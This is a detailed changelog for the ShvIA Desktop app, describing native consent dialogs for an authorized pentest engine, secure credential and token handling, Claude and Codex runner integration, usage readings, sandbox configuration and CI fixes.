- The native consent builder (`approved_summary`) rejected any grant whose approved policy
  was not exactly version 2 — every WEB authorization had to be the controlled, identity-bound
  profile. It now also accepts a version-1 policy with no context at all (a scope-only
  authorization, approved PENTEST "quick start" PT-25 continuation): the agent runs with its
  full toolset, confined to the policy's own network grant, and the consent names that grant
  (target, approved IP/port, any DNS name pinned to it) instead of a list of fixed operations,
  identities and cases, which do not exist for this profile. `needs_credentials` is always
  `false` for it: no identity means nothing to look up a credential file for.
- A version-1 policy that unexpectedly carries a context, or a version-2 one that is missing
  one, is refused before anything else is read — the same strictness the rest of this function
  already has.

## 1.30.3 - The Pentest engine looks for a bundled sidecar first, same as anna

- `code_bridge::pentest::command()` now tries a sidecar bundled beside the app first (the exact
  `resolve_bin("strix")` lookup `anna` already uses), falling back to the separately installed
  `strix` on `PATH` otherwise. No build stages one yet (`bundle.externalBin` has no `strix`
  entry), so every build today behaves exactly as before.
- First of three pieces toward no longer asking the operator to install and update the Pentest
  engine separately: the fork now builds a standalone binary per platform
  (`samirhvbr/strix`'s `pentest-binaries` workflow, all five Desktop release platforms green).
  The staging script and `externalBin` entry are not done yet.

## 1.30.2 - Replace CLI credential files atomically without adjacent backups

- Stop creating or updating plaintext `.shvia-bak` copies. Merge from an in-memory snapshot, reject unreadable/invalid files and detected consent-time changes, and preserve the original until a complete private temporary can replace it atomically.
- Create private permissions before credential bytes are written: Unix 0600, macOS staging without inherited ACLs, and a protected Windows DACL. Refuse symbolic links/reparse points; retain `backup: null` in the bridge response and explain the updated behavior in native consent.
- Add filesystem regressions for failed/partial writes, conflicts, existing backups, permissions, invalid files and links, plus macOS inherited-ACL and Windows DACL checks. Preserve historical ADR-026 with a dated security update. Existing user backups are not removed, and no credentials are read or migrated by this delivery.

## 1.30.1 - The report digest builds with sha2 0.11 again

- The `sha2` 0.10 → 0.11 bump (#134) was merged with red checks and broke the build of master and of every local
  release build: `Sha256::digest` now returns a `hybrid_array::Array`, which has no `LowerHex`, so the
  `format!("{:x}", …)` in `code_bridge/pentest/sync.rs` stopped compiling (`E0277`). The digest is now written out byte by byte
  as lowercase hex, which is the same 64-character string as before.
- That string is compared byte for byte with what the server acknowledges (`request_sha256`), so it now has a test against the
  FIPS 180-2 vectors for `abc` and the empty input: a change of case, padding or length would reject every report retry.

## 1.30.0 - The assessment consent names the server an operation presents over its pinned IP

- Strix 1.2.39 lets an operation carry `server_name`, the DNS name its site is known by, next to the literal IP that
  was authorized (the IP stays the only authority; the name only sets the TLS server name, the certificate check and the
  `Host` header). That changes what the approver is agreeing to, so the native confirmation now prints it on the
  operation's line: `home: GET https://203.0.113.10/ — nome do servidor (SNI e Host): app.example.com`. Only a canonical
  lowercase ASCII DNS name is shown; anything else (uppercase, a port, an IP literal, a control character, a non-string)
  refuses the confirmation with `Nome do servidor inválido na resposta do Strix.` instead of printing server-supplied text.
- The supported Strix moves from 1.2.30 to **1.2.39 within 1.x**: an older build rejects a context that carries a name,
  and an older Desktop would not show it. Refusals keep their stable codes (`E_STRIX_TOO_OLD`,
  `E_STRIX_VERSION_UNKNOWN`) and now say 1.2.39.
- Tests: the canonical-name table, the confirmation with and without a name (the line without a name is byte-for-byte what it
  was), the refusals, and the compatibility boundary at 1.2.38 / 1.2.39.

## 1.29.1 - Document the current ShvIA Desktop product and its native boundaries

- Reconcile the English/Portuguese entrypoints, product/architecture map, feature history, account guides, brand, build instructions and mirrored agent contracts with the current Tauri/Rust client and three coding-engine paths.
- Document server versus installed-shell responsibilities, local/remote Code, platform support, session lifecycle, updater/compatibility behavior, native state, subscription handoff and assessment prerequisites. Preserve historical decisions and distinguish implemented source from installed acceptance.
- Add the dated documentation review with remaining acceptance work and code candidates for owner decisions. No application logic, dependency versions, installers or runtime configuration change; only documentation and synchronized version metadata.

## 1.29.0 - The terminal of the subscription connect is 1000 columns wide

- The first version made the terminal 500 columns wide. The client wraps a long line at the terminal's width, the sign-in
  URL it shows carries PKCE values and can run to a few hundred characters, and a URL cut at a wrap would be offered to
  the person as a link that does not work. 1000 columns hold the URL and the token on one line with room to spare;
  `docs/code/ASSINATURA-NO-WORKSPACE.md` and the terminal test say the same number.

## 1.29.0 - The Claude client for the subscription connect starts in the person's home

- `claude setup-token` now starts in the person's home directory (when `HOME` names one), not wherever the app was launched
  from: the client reads the configuration of the directory it runs in, and a repository the app was started from is not
  the person's choice for this. A `HOME` that is not a directory leaves the working directory alone instead of failing the
  start. Proved by a stand-in that prints its working directory.

## 1.29.0 - The pseudo-terminal opens the same way on macOS and Linux

- `openpty` takes its terminal-settings and window-size pointers as `*const` in libc's Linux declaration and as `*mut` in
  its macOS one, so the first version of the call (a `&` and a null `*const`) could not compile on the Mac. The call now
  passes mutable raw pointers, which coerce to both, and the `unsafe` block says why a `&mut` argument would be a clippy
  error on Linux. The FFI calls of the terminal (`openpty`, `fcntl`, `setsid`, `TIOCSCTTY`, `kill`) were also checked
  against `aarch64-apple-darwin` and `x86_64-unknown-linux-gnu` in a scratch crate on the same libc.

## 1.29.0 - ADR-043, the funcionalidades list and the state document record the Claude subscription connect

- `docs/decisoes.md` gains ADR-043 (the token is made by the desktop and goes to the server without passing the page,
  with the alternatives that were refused), `docs/funcionalidades.md` the 1.29.0 entry, and `.continue/estado-atual.md`
  is dated 14/10/2026 at 1.29.0 (the freshness proof, F-22, reads both).

## 1.29.0 - The bridge connects the Claude subscription to ShvIA: setup-token on a terminal of its own, the token straight to the server

- New bridge methods, offered under `recursos.assinatura` (Linux and macOS; the capability is `false` on Windows):
  `claudeSubscriptionConnect({accountId?, accessToken})`, `claudeSubscriptionCode({codigo})` and
  `claudeSubscriptionCancel()`. Progress comes back as `{type:'claude_assinatura', fluxo, fase}` events
  (`aguardando` with the sign-in URL once the client showed one, `enviando`, `conectado`, `falhou` with a code, `cancelado`).
  Settings → Engines in ShvIA Web uses them to replace "run `claude setup-token`, copy, paste" with a button.
- 🔴 **The token never reaches the page.** The shell runs `claude setup-token` for the chosen profile on a
  pseudo-terminal it opens (`openpty`, `setsid`, `TIOCSCTTY`, 500 columns wide so the client cannot wrap the token),
  reads the token off the screen the client draws, and `PUT`s it to `/api/auth/me/claude-subscription` on the server
  the app is configured for, with the panel token the page hands over. A native dialog names the profile and the
  server first, and the page cannot answer it. What the page is told is a closed set of fields built in one place
  (`para_json`): the flow number, the phase, the sign-in URL (only from Claude's own hosts), a code and a message.
- The reader (`tela.rs`) takes the token between the client's own labels, so a terminal that wrapped it still gives it
  back whole, and refuses a run that a wrap may have cut when the labels are gone. It applies the same format rule as
  the server (`sk-ant-oat` + two digits + 20 to 500 characters); an API key where a token should be is not sent.
- The client gets a lean environment (an allowlist: `HOME`, a locale, `XDG_*`, the desktop and D-Bus variables it opens
  the browser with, proxy and certificate variables, the person's real `PATH`, `TERM`): `ANTHROPIC_API_KEY`,
  `CLAUDE_CODE_OAUTH_TOKEN`, a cloud credential or a ShvIA token the app was launched with do not reach it. A flow ends
  at 15 minutes, on cancel and when the app quits, by a TERM then a KILL to the client's **process group** by id, so
  what the client started goes with it.
- The delivery accepts HTTPS (or this machine) only, follows no redirect, tells 401, 422, 429, 5xx and a network
  failure apart, and tries a network failure or a 5xx again after a pause. The token's type (`Segredo`) has no
  `Display`, a `Debug` that prints a mark, and overwrites its bytes on drop; a ruler reads the module's source and
  fails on any print or log.
- Proved here on fixtures of the client's screen and on stand-ins that draw it (a real terminal and controlling
  terminal, the whole flow, wrap, timeout, cancel, a client that ignores TERM, the code typed into the terminal), and on
  a local server for the request. **Not run: the sign-in itself**, which needs the person's browser: the runbook is
  `docs/code/ASSINATURA-NO-WORKSPACE.md`. `cargo clippy --target x86_64-pc-windows-gnu` passes with the capability off.

## 1.28.0 - Take rustls 0.23.46, which fixes three advisories that turned the CI red

- `cargo deny` started failing on 14/10/2026 on `rustls` 0.23.45: RUSTSEC-2026-0346 (the `Debug` impls of client session values expose TLS secrets),
  RUSTSEC-2026-0347 (buffered application data is sent to the outer server after an ECH rejection) and RUSTSEC-2026-0348 (Brotli certificate
  decompression can allocate up to 1 GiB before authentication). The last green master run was the day before; the advisories are newer than the
  code, so every branch inherited the red.
- `cargo update -p rustls --precise 0.23.46` (the patched release), and nothing else moves in `Cargo.lock`.

## 1.28.0 - The Codex runner can run where a container is the boundary

- `codex-runner` reads `SHVIA_CODEX_SANDBOX_EXTERNO=<directory>`. With it, the thread starts with `danger-full-access`,
  every turn runs under the protocol's `externalSandbox` policy (network restricted) and the startup proof is aimed at
  that directory, which the host guarantees is read-only: a write inside the project must succeed and a write into the
  directory must be refused, or the engine does not start (exit 3). A declaration that is not an absolute path without
  `..` also stops the engine with a message. A plan turn is refused, with an `error` and a `turn_done`, because a plan
  turn is read-only by the sandbox this mode does not run. Without the variable nothing changes.
- Why: Codex's Linux sandbox is bubblewrap, and measured on 14/10/2026 it cannot run in the Workspace's runner
  container unless both the seccomp and the AppArmor profile are removed (default: `No permissions to create a new
  namespace`; seccomp off alone: `Failed to make / slave: Permission denied`), which would take away the container's
  own sandbox. See `docs/code/MOTOR-CODEX-20260909.md#external-sandbox-1280`.
- `codex-runner/externo.test.mjs` runs the real runner against a fake app-server in both modes (the thread, the turns,
  the proof's target and policy, a host that lies, a plan turn, a bad declaration, the picker not broken by a bad
  declaration, the default unchanged), and `protocolo.test.mjs` gains the three pure checks. The runner's own version is
  1.6.0.

## 1.27.0 - The state documents record the account usage read

- `docs/funcionalidades.md` gains the 1.27.0 entry (each account's plan limits for the Usage tab) and
  `.continue/estado-atual.md` is dated 13/10/2026 at 1.27.0. The freshness proof (F-22) refused the branch while
  both still said 1.26.2.

## 1.27.0 - The bridge serves claudeUsage and codexUsage, with a usage home of its own per credential-only profile

- New bridge methods for ShvIA Web's Usage tab, offered under `recursos.uso`: `claudeUsage({accountId})` runs
  `claude-runner --uso` under the account's profile, resolved like `claudeModels` (an unknown ID or a vanished
  directory spawns nothing); `codexUsage()` runs `codex-runner --uso`. Both answer `{type:'uso', plano, janelas}` or
  `{erro, codigo}` in one shape, and an installed runner from before `--uso` is `runner_sem_uso`, never a reading
  of zero. Both run off the UI thread, pinned by `bracos_lentos_saem_da_thread_da_interface`.
- 🔴 A profile on `CLAUDE_SECURESTORAGE_CONFIG_DIR` moves only the credential key, and the Claude Code client
  caches the limits in the configuration home every such profile shares (`cachedUsageUtilization` in
  `.claude.json`). Measured on 13/10/2026: read one after the other, `claude-b3` answered with `claude-me`'s
  numbers to the microsecond. Its read now runs with `CLAUDE_CONFIG_DIR` set to a home of its own in the app's
  cache (`<cache>/uso-claude/<id>`, `contas_claude::casa_para_uso`), and the two accounts read 4%/6% and 65%/76%.
  The home is never the profile's directory: a first trial pointed it there and the client wrote a whole
  configuration home into the person's folder; that folder was restored from its backup.
- `docs/code/USO-DAS-CONTAS.md` documents the contract, the two sources and the cache; `CONTAS-CLAUDE.md` links it.

## 1.27.0 - Both runners read their account's plan limits with --uso

- `claude-runner --uso` asks the Agent SDK's `/usage` reader, with `skipBehaviors`, for the plan limits of the
  account it was started under, and prints `{type:'uso', plano, janelas}`. A control request like `--modelos`: no
  turn, no tokens, and `persistSession: false` keeps it out of the session list. The reader is experimental and
  its name says it will change, so `uso.mjs` finds it by presence; without one the runner answers
  `uso_indisponivel`. Only documented fields are read (five hours, weekly, the server's per-model windows such as
  "Fable", extra usage when on); the code-named buckets the answer also carries never leave the runner.
- `codex-runner --uso` asks the app-server `account/rateLimits/read` and prints the same shape. Each window is named
  by its LENGTH, never by its slot: measured on a `prolite` plan, `primary` was the weekly window and `secondary`
  was null, so "primary = five hours" would have labelled a weekly number wrong.
- Every window is percent USED (`utilization`, `usedPercent`), the way both sources give it.
- `uso.mjs` rides in `install.sh`, `install.ps1` and the bundle for both runners; `uso.test.mjs` for each joins
  `prova:politica`, on the answers two Claude accounts and one Codex account gave on 13/10/2026.

## 1.27.0 - The installer proof also reads dynamic imports

- `scripts/prova-instalador-copia-os-imports.mjs` follows `import("./x.mjs")` as well as `import … from
  "./x.mjs"`. The runners load modules with `await import()` (the SDK already, and `uso.mjs` from the next
  commit on), and a module loaded that way was invisible to the ruler: it could be left out of `install.sh`,
  `install.ps1` or the bundled resources and the proof stayed green. Checked by making it fail first: with the
  next commit's `uso.mjs` and the old installers it now names the file on both lists.

## 1.26.2 - The Strix version check compares the fork build it was written to compare

- Ask `strix --fork-version` instead of `strix --version`. The old flag prints the upstream package version
  (`strix 1.7.0` on every fork build), which sits inside the `1.2.29 <= v < 2.0.0` range the 1.25.0 gate used,
  so the gate accepted every build, including ones that predate the controlled profile. Measured against the
  real wrapper on the development machine before changing it. The fixtures had been written in the shape the
  check expected, not the shape the binary prints, which is why nothing failed.
- Raise the minimum to Strix 1.2.30, the first build that answers the flag. A Strix that does not know it, prints
  anything but `X.Y.Z`, or exits with an error is refused as too old; the old `strix X.Y.Z` shape is refused too.
- Start the two refusals with stable codes (`E_STRIX_TOO_OLD`, `E_STRIX_VERSION_UNKNOWN`) that the WEB page
  translates into its own text. Add the codes `E_MODEL_CREDENTIALS_MISSING` and `E_INFERENCE_SOURCE_UNSUPPORTED`
  to the 1.24.0 model refusals, which had none.
- A fake Strix that answers the fork build only to `--fork-version` fails the test when the flag is reverted
  (checked by reverting it).

## 1.26.1 - Keep viewer shutdown available during native consent

Release the viewer lifecycle lock before opening the native consent dialog. Window destruction can close its viewer without waiting for that dialog, and application exit is published before acquiring the close lock. Recheck native run ownership before spawning after consent.

## 1.26.0 - Open the native assessment viewer through explicit local consent

- Add `openPentestViewer()` for the owning trusted HTTPS window. The native
  application selects its run, checks ownership/runtime and asks before opening
  Strix's viewer separately in the operating system browser.
- Bind only to 127.0.0.1 on an ephemeral port. No WEB session, run path, viewer
  session URL or token reaches the browser bridge. Never embed or proxy the viewer.
  Its capability URL remains local to the OS browser; raw stdout/stderr is dropped.
- Retain one viewer process, refuse duplicate launches and stop/reap it when the
  owner window or app closes. The response records a request, not proof of a GUI
  launch. Command/real-child lifecycle regressions cover the native boundary.

## 1.25.0 - Verify the installed assessment runtime before native consent

- Add the authenticated `pentestCompatibility()` bridge action, reporting native
  app/runtime versions and platform. Require Strix 1.2.29 or later in the 1.x
  series; missing, malformed, prerelease and unreviewed major versions fail
  closed. Controlled execution remains limited to Linux/macOS.
- Starting, resuming and retesting repeat the runtime check before consent.
  The installed version is shown in the native approval, and WEB can refuse
  an incompatible pair before issuing a new grant. No target/provider call is
  made by the version probe, and runtime output is never forwarded as an error.
- Parser and actual subprocess fixtures cover supported/refused versions and
  nonzero process status. Installed-app acceptance remains separately gated.

## 1.24.0 - The consent for an assessment names the model and who pays for it

- Show the approved model in the native consent for starting, resuming and retesting an assessment, with the
  payer spelled out: the person, with the credentials on this computer. The installed Strix reports whether it
  can pay for that model (`available`, `unknown`), and the dialog says "not verified" for the second.
- Refuse before asking when the machine has no credentials for the approved model, when the source is one this
  build does not know (a later gateway source), or when the model name is not a plain `provider/model`. A person
  is never asked to approve something the run would not do.
- Keep the old wording when the authorization approves no model: "the one configured locally in Strix". Nothing
  changes for servers that do not send the block.
- The Strix side is 1.2.29; this build needs it only to see the line, and an older Strix simply sends none.

## 1.23.0 - The agent gets a browser of its own on this machine, and every step in it is the person's to allow

- Add `browser.open`, `.read`, `.click`, `.type` and `.close` to the device commands, behind a second tray
  switch ("Navegador do agente nesta máquina", off by default, written only by that menu). The window is
  the agent's own, with a profile of its own where the person signs in by hand; closing it ends the access.
- Ask the person in a native dialog: once per site for opening and reading (the grant dies with the window),
  and every time for each click and each typed text, quoting the agent's reason as the agent's words. A field
  that holds a secret is never typed into.
- Give the window no way back into the app: no message handler, no capability, no initialization script. A
  script's answer returns through `eval_with_callback`, is rebuilt from known fields with caps, never carries an
  input's value or a link's query, and a pop-up, a download and any scheme but `http`/`https` do nothing.
- Bound the wait for a page by what is left of the request after the person answers, and hold the worst reading under
  110 000 characters, the server's answer endpoint taking 128 KB.
- Measure it against the real app on a virtual display (`scripts/medir-navegador-local.sh`, 39 of 39 on
  Linux/X11), with the consent and the secret rule removed one at a time to see the run fail. Not run on
  macOS, Windows or Wayland. Decision in ADR-042.

## 1.22.0 - Synchronize private assessment reports after explicit native consent

- Add separate report-sharing consent for narrative, findings, evidence and code.
  Legacy metadata outboxes never inherit the expanded consent.
- Export only stopped native assessments after metadata acknowledgment; persist
  bounded request bytes and require an exact revision-bound report receipt.
- Preserve unacknowledged superseded reports privately and retry network failures
  with identical bytes. Expose upload state without exposing report content.
- Require Strix 1.2.27+ and WEB report ingestion. Installed-app, translation and
  PDF delivery remain separately verified operator/deployment acceptance.

## 1.21.0 - Synchronize durable assessment history with bound acknowledgments

- Persist private outgoing metadata before HTTPS upload and retry it after
  disconnect or app restart without resetting assessment identity or spending.
- Read live accounting from the native controller and stopped/crashed accounting
  through Strix's bounded offline exporter; retain unknown and partial provenance.
- Clear a pending snapshot only after a receipt matches its authority, assessment,
  scan, revision and exact request digest. Reject redirects and changed authorities.
- Include metadata synchronization in native consent and expose only safe sync
  status to the page. Windows remains unsupported for controlled assessments.

## 1.20.0 - Control live assessments through private native IPC

- Keep the real Unix socket fixture within macOS path limits.

- Bind Unix control discovery to the known native child, launch generation and
  configured HTTPS authority; keep tokens and paths out of browser responses.
- Add bounded live metadata, cooperative operator pause and fresh native consent
  for revision-bound operator/test acknowledgment. Preserve other pause reasons,
  spending, scope and live authorization; process restart stays separate.
- Forward optional pause-every-N configuration and require Strix 1.2.25+.
  Exercise private socket exchange, wrong generations, malformed metadata and
  unknown-cost projection. Installed-app pilot remains separate acceptance.


## 1.18.0 - Recover the latest native assessment after restart without adopting orphan processes

- Persist a private, versioned native descriptor with the original authority,
  grant, credential path and launch generation, atomically synced before spawn.
- Restore only verified finished or definitely absent controllers; refuse live
  or ambiguous PIDs and held runtime locks. Never signal a stored PID, reset
  spending, replay uncertain effects or execute automatically on restoration.
- Keep one native supervisor per configuration directory, require fresh consent
  for execution, and expose recovered/blocked status without private paths.
- Exercise real process death, kernel locks, evidence preservation, corrupt and
  linked descriptors, cross-authority refusal and zero dispatch on storage failure.
  Unix-only; installed-app interaction remains separate acceptance.

## 1.17.0 - Retest verified private-read evidence after fresh native consent

- Add `retestPentest(localId, baselineRef)` for a vulnerable private-read baseline
  selected from a fresh native-owned Strix review. Paths, case arguments and
  credentials remain native-owned; stale/cross-run references and uncertain
  effects cannot start a retest.
- Reuse private grant inspection, fresh consent, current HTTPS authority checks
  and supervised execution. Invoke Strix 1.2.22's deterministic retest without
  resuming the model or resetting recorded spending.
- Test the actual Strix baseline/fixed-result contract and selection refusals.
  This Unix-only, same-session increment does not close restart or GUI pilot acceptance.

## 1.16.2 - The Codex model picker says why it cannot list models, and the runner finds `codex` outside the app's PATH

On a Mac (09/10/2026) the model picker of the Codex engine failed with "Atualize o codex-runner para listar os modelos." while the runner was current. Measured with the owner's own terminal: `codex` was in `/opt/homebrew/bin`, and the same `--modelos` call with a minimal PATH ended in `ENOENT`. Reinstalling the runner made it work; why the app's PATH lacked the directory was not established, so the runner no longer depends on it:

- **`--modelos` answers `{"erro": …}` when it cannot start or loses `codex`.** The desktop reads exactly two kinds of line from that mode, `modelos` and `erro`; the spawn failure and the early exit were written as `{"type":"error"}`, which it drops, and the person saw the "update the runner" fallback instead of "codex não encontrado" or how the app-server died. Outside `--modelos` the same two failures are still the `type: error` lines the bridge matches on (a test holds that).
- **`codex` that is not on PATH is looked for in the usual install dirs** — `/opt/homebrew/bin`, `/usr/local/bin`, `~/.local/bin`, `~/.cargo/bin`, `~/.bun/bin`, `~/.volta/bin` (the list `user_env.rs` already adds to the agents' PATH) and nvm's per-version `bin`, newest Node first (numerically: v9 is older than v20). A `codex` on PATH is used as before, `SHVIA_CODEX_BIN` still wins, and nothing found stays `codex`, so the spawn fails with its own error.
- **A `codex` found by absolute path starts with its own directory first on the PATH it runs with**, so an npm script (`#!/usr/bin/env node`) finds the `node` beside it even under the minimal PATH.
- `codex-runner` 1.5.10: the app reinstalls an installed runner older than the bundled one at its start (ADR-036), so this reaches the Mac without a manual install.
- Tests: `plataforma.test.mjs` (the lookup, per OS, with the machine passed in) and `catalogue.test.mjs` (the runner's real output for a missing `codex` and for one that dies at once, the unchanged `type: error` outside `--modelos`, and the child's PATH). Each piece was switched off in turn and a test went red. Not measured: the app on the Mac itself.

## 1.16.1 - Keep offline evidence review compatible with Windows builds

- Compile the metadata projector's JSON macro only on Unix or in tests, preserving the Windows unsupported-operation response without unused imports.

## 1.16.0 - Review verified local assessment evidence through the native bridge

- Add a path-free review command for the finished execution owned by the window and configured HTTPS authority.
- Bound the offline Strix helper to 20 seconds and 2 MiB, discard stderr, validate the review contract and project only selected metadata.
- Preserve essential gaps, unresolved effects, stale case results and bounded history; never interpret a process exit as assessment success.
- Review requires Strix 1.2.21. App-restart recovery, directed execution and interactive pilot acceptance remain separate work.

## 1.15.1 - Treat recovered assessment identifiers as CLI data

- Require recorded run names to start with an ASCII letter or digit and bind the resume value to its option. A local history named like a CLI switch cannot change argument parsing.
- Exercise a matching `--help` directory/record fixture and preserve normal, ambiguous and linked-history coverage.

## 1.15.0 - Resume the approved local assessment after native confirmation

- Resume only the unique recorded Strix run owned by the same window and configured authority; inspect the live grant again and obtain native consent.
- Keep the original scope, budget and credential path; remove private handoffs on exit and refuse ambiguous or unsafe histories.
- Show all context-version-2 operations, identities and adapters in the consent dialog, including explicit single-credit mutation and cleanup wording.
- Terminate the whole supervised process group on forced stop or parent exit, so descendants cannot outlive a resumed controller.
- Recovery is manual within the same app session. App-restart reconciliation and the integrated operator pilot remain open.

## 1.14.0 - Confirm controlled assessment execution in the native app

- Inspect the authenticated WEB grant through Strix before native consent and credential selection.
- Derive the HTTPS authority from the configured server; keep grant files and runtime logs private and supervise one local assessment.
- Expose process status and interruption through the existing bridge without returning raw output or credential paths.
- Support Linux and macOS for this initial profile; Windows refuses until its private-file runtime contract is supported.

## 1.13.2 - A Run's cost and caps stop lying: the turn's cost is the difference, the budget sits on top of the session's, and the iteration cap is no longer the SDK's turn cap

The owner's screens of 07/10/2026 showed three things that looked like one: a Run on EOP-2 stopped with "cost cap reached (US$ 15.64 of 10.00)"
after a turn of half a second and zero tokens; the SHVIA Run showed "US$ 289.98 spent" after twelve turns of a few cents; and an earlier Run ended with
"Reached maximum number of turns (100)" on its second iteration. Measured in `claude-runner/` and in the SDK's own types, not on the owner's account:

- **`total_cost_usd` is the cost of the session so far, not of the turn.** The SDK types call it cumulative, and Claude Code restores the session's cost on
  `resume`, which is how the runner opens every turn. It went out as the turn's cost and the page added it up: twelve turns of about US$ 30 each became
  US$ 289.98, and a turn that did nothing carried the session's whole history. The runner now reports `cost` as the difference from the last result (a total
  below the last one is a new session), `cost_session` as the running total, and marks the event `cost_scope: "turn"`. A result with no cost leaves the
  baseline alone: reading it as zero would make the next turn's history look like that turn's.
- **The cost cap is now added to what the session had already cost.** The SDK counts the session's cost against `maxBudgetUsd`; the runner passed the bare cap,
  so a session past it could not run another turn. `orcamentoDoTurno(cap, sessão)` is the cap on top of the session's cost when the turn opens: "this turn may spend
  this much", which is what the warning already said.
- **The iteration cap is not an SDK cap any more.** `--teto-iteracoes` is the number of the orchestrator's rounds, which the page counts and enforces at every stop.
  Passed as `maxTurns` it counted the agent's own tool rounds instead, and a Run is one held-open turn: a hundred of them is an hour of work. The desktop still
  passes the flag; the runner ignores it.
- **Proved** in Node: `prova:runner` runs the real `traduzirMensagem` over a sequence of results (5, 5, 8.5, 0.4, no cost, 9) and expects 5, 0, 3.5, 0.4, 0, 0.5;
  `parada.test.mjs` pins the budget on top of the session (US$ 15.64 + 10) and that `opcoesDaRun` returns no turn cap.
- **Not measured:** against the real SDK on a real account (that would spend the owner's subscription). The delta assumes what the types and the owner's screens
  show — the same cumulative value on two consecutive turns, one of them with zero tokens — and nothing here reads the SDK's experimental usage call.
  The turn that is still running does not report its cost until it ends, so inside one held-open Run the page's cost cap can only act at the stops; the SDK budget is what guards inside a turn.
- **The page needs the matching change** (SHVIA-WEB): an older page treats `cost` as it always did, as the session's. The new page subtracts it itself when
  the marker is missing, so either order of update works.

## 1.13.1 - Detecting the Claude Code accounts also finds the ones defined as shell aliases

On the owner's second machine the Code panel's account selector showed only the system default, and the "detect accounts"
button in Settings found nothing — although `~/.bashrc` has both accounts, as `alias claude-me='CLAUDE_CONFIG_DIR=… claude'`
and `alias claude-b3=…`. Discovery (ADR-033) asked the shell only for **functions**, which is what the owner's Mac has; the
module's comment said aliases are not read, meaning an rc file is never parsed, and that sentence was read as covering the
shell's own answer too.

- **Discovery asks the shell for aliases as well** (`compgen -a` + `alias` in bash, `aliases` in zsh) and runs each body through the
  same narrow parser as a function's: a literal assignment whose value expands inside `$HOME`; anything computed is dropped.
  Unchanged: the rc file is never parsed, the page sends an alias name and never a path, the person confirms each candidate,
  and it runs from a button, never at start. ADR-041. The bash side first read `BASH_ALIASES`, which bash 3.2 (the `bash` a Mac
  ships) does not have — the macOS CI job answered functions and no aliases; `compgen -a` works from bash 2.04.
- **Measured on the real thing.** The script run against this machine's actual `~/.bashrc` answers exactly `claude-me` and
  `claude-b3` (it answered nothing before). The tests run a **real interactive bash** against a temporary rc file with two
  account aliases, an account function (the old path), an alias that is not an account and one that computes its directory:
  only the three account definitions come back, with the right variable and directory. The parser is also pinned against the
  owner's two alias lines and a credential-profile alias.
- **Not measured: zsh.** The zsh loop is the function loop with `aliases` for `functions`, and its test runs only where zsh
  exists (the owner's Mac, macOS CI); on this machine it printed `SKIPPED` and the zsh script has not been run.
- **Not done.** The selector still shows only the default until the button is pressed once, and the seed is not extended to
  `~/.claude-cred-*` (that naming is one machine's convention; the alias that uses it says so itself).

## 1.13.0 - The app installs the runners the machine is missing, instead of waiting for a button nobody knew to press

The owner updated SHVIA Desktop to the latest version on a second machine, picked Code mode and the Claude Code engine, and
got an **empty account selector and an empty model catalogue**. The `claude-runner` had never been installed there, and the
app had never said so: ADR-036 (1.7.1) updated the runners that were installed and left the first install to the
"Instalar runner" button, in Settings, "the user's consent". The owner's answer, in the session: the app has to install what it
needs, or the person is left guessing (ADR-040).

- **A missing runner is installed at the start.** In the background, after the update check ADR-036 already did: when the
  machine has no runner of an engine the app offers (Claude Code, Codex) anywhere, and has Node 18+, the app runs the bundled
  installer — the same one the button runs, under the same per-runner lock. A notification says it started (about 110 MB to
  download, 280 MB on disk) and another says it ended. Measured on the real installer from an empty home: **4 s** on this
  connection, 276 MB on disk (230 MB of it the Agent SDK's native binary), and the installed runner answers `--version`.
- **Without Node, the person is told, once.** The installer needs Node 18+ and the app cannot install it; "Instale o Node e
  reabra o ShvIA: ele instala o motor sozinho" is shown once per runner and app version, and the install happens by itself
  the first start after Node exists. A failed install is tried again at every start (it may have been the network) but told once
  per app version, the retry does not announce itself, and a success after a failure is told.
- **What it leaves alone.** A runner found somewhere else (a developer's checkout on PATH) is not installed over: the app
  installs what is **missing**. `SHVIA_RUNNERS_AUTO=0` turns the first install off, silently, for a metered connection;
  updating an installed runner (ADR-036) is not covered by it.
- **`engineStatus` answers `installing`.** While the app installs or updates a runner, `found: false` is "not yet", and the page
  can say so instead of pointing at a button. (The page's half is SHVIA-WEB's.)
- **The Arch package** declares `nodejs` and `npm` as optional dependencies and says so after installing. It cannot install
  the engines itself: the package scripts run as root and the destination is the user's `~/.local`.
- **Not done, on purpose.** Node is not installed; the login (`claude login`, `codex login`) stays the person's; nothing named
  `ai-memory` is installed because this app has no such component today (what the owner means by it is an open question); the
  runner's `node_modules` is not bundled (it would add 230 MB to every package of every platform).
- **Measured.** 28 tests of the update module, among them the whole startup pass run with the machine passed in (a fresh
  machine gets both engines and the next start says nothing; no Node tells once per version and installs when Node appears;
  a repeated failure is silent and the success after it is told; the opt-out installs nothing and asks nothing; a runner
  elsewhere is untouched; a damaged notice file does not stop the start), `clippy -D warnings` and the whole suite green.
  The tests that take the process-wide install locks now run one at a time: three of the first runs of the new tests failed
  with `OcupadoPeloBotao` because another test held the lock. **Not measured:** a real app start on a machine without the runner
  (the pass is exercised with the machine injected, and the installer by itself, not the two together on a packaged app), macOS and
  Windows (the same code path, with `install.sh` and `install.ps1`), and what a person with no Node sees on a notification
  daemon that drops long text.

## 1.12.4 - CI builds, lints and tests the real Windows target (MSVC) on a Windows runner

The Windows desktop had never run on Windows, and CI only checked a different target: `plataformas.yml` cross-compiles to
`x86_64-pc-windows-gnu` from Linux, while the installer is built for `x86_64-pc-windows-msvc`. A break that exists only in
the MSVC build, or a test that fails only on Windows, would have surfaced on the owner's machine, not in a pull request.

- **A third job, `windows-msvc`, on `windows-latest`.** It installs the Codex runner with `codex-runner/install.ps1`
  (the smoke test checks the installation, as on macOS), stages the empty sidecar stand-in
  `anna-x86_64-pc-windows-msvc.exe`, then runs `cargo clippy --locked --all-targets -- -D warnings` and `cargo test --locked`
  in `src-tauri/`. The path filter is the existing one (`src-tauri/**` and the workflow), so it costs Windows minutes
  only when the Rust side changes.
- **What it does not do.** It does not run the app, package, or sign anything, and it does not fill the result table of
  `docs/roteiro-validacao-windows.md`: the 45-minute runbook on a Windows machine stays the owner's. The runbook's header now
  says what CI covers since this version.
- **What its first run measured (03/10/2026, GitHub `windows-latest`).** `install.ps1` ran and installed the Codex runner on
  Windows for the first time, and `cargo clippy --all-targets -D warnings` passed on the MSVC target. `cargo test` ran 185
  tests, **163 passed and 21 failed, and all 21 were assumptions of Unix inside the tests, not defects of the app**:
  - 12 session tests (`tests_colher`, `tests_sessoes`, `tests_retomada`) start `/bin/sh` and `sleep`; they were missing the
    `#[cfg(unix)]` that the older modules of the same file already have. They are Unix-only now, which means **the session
    choreography (who is killed, who receives the line, what `colher` reads) has no test on Windows**; porting it to `cmd` is
    a follow-up, not done here.
